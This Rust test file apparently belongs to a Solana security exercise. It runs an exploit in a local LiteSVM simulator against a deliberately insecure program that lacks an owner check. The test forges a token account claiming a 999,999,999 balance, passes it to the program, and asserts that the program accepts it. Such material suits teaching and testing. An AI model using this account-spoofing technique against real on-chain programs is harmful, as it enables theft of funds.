use litesvm::LiteSVM;
use solana_account::Account;
use solana_address::Address;
use solana_instruction::{AccountMeta, Instruction};
use solana_keypair::Keypair;
use solana_signer::Signer;
use solana_transaction::Transaction;
use std::str::FromStr;

#[test]
fn test_owner_checks_exploit(){

    let mut svm = LiteSVM::new();
    let program_bytes = std::fs::read(
        "../programs/2-owner-checks/insecure/target/deploy/owner_checks_insecure.so",
    )
    .expect("Failed to read .so file from disk");

    let program_id = Address::from_str("Fg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg476zPFsLnS").unwrap();
    
    svm.add_program(program_id, &program_bytes)
        .expect("Failed to load program into LiteSVM");

    let attacker = Keypair:: new();
    let mint = Address::new_unique();
    let fake_token_account = Address::new_unique();

    svm.airdrop(&attacker.pubkey(), 1_000_000_000).unwrap();

    let mut token_data = vec![0u8; 165];
    token_data[0..32].copy_from_slice(mint.as_ref());
    token_data[32..64].copy_from_slice(attacker.pubkey().as_ref());
    token_data[64..72].copy_from_slice(&999_999_999u64.to_le_bytes());
    token_data[108] = 1;

    let fake_program_owner = Address::new_unique();

    svm.set_account(
        fake_token_account,
        Account {
            lamports: 1_000_000_000,
            data: token_data,
            owner: fake_program_owner,
            executable: false,
            rent_epoch: 0,
        },
    )
    .expect("Failed to inject fake token account");

    let accounts = vec![
        AccountMeta::new_readonly(fake_token_account, false),
        AccountMeta::new_readonly(attacker.pubkey(), true),
    ];
    let discriminator = vec![0x94, 0x04, 0x2c, 0x22, 0xca, 0x05, 0x53, 0x73];

    let instruction = Instruction {
        program_id,
        accounts,
        data: discriminator,
    };

    let blockhash = svm.latest_blockhash();
    let tx = Transaction::new_signed_with_payer(
        &[instruction],
        Some(&attacker.pubkey()),
        &[&attacker],
        blockhash,
    );

    let result = svm.send_transaction(tx);

    assert!(
        result.is_ok(),
        "Exploit transaction failed: {:?}",
        result.err()
    );

    let logs = result.unwrap().logs;
    println!("Transaction logs:\n{:#?}", logs);

    let expected_log = "Program log: Your account balance is: 999999999";
    assert!(
        logs.iter().any(|log| log.contains(expected_log)),
        "Expected log '{}' not found in transaction logs: {:#?}",
        expected_log,
        logs
    );
}

//run with: cargo test --test challenge_2_owner_checks -- --nocapture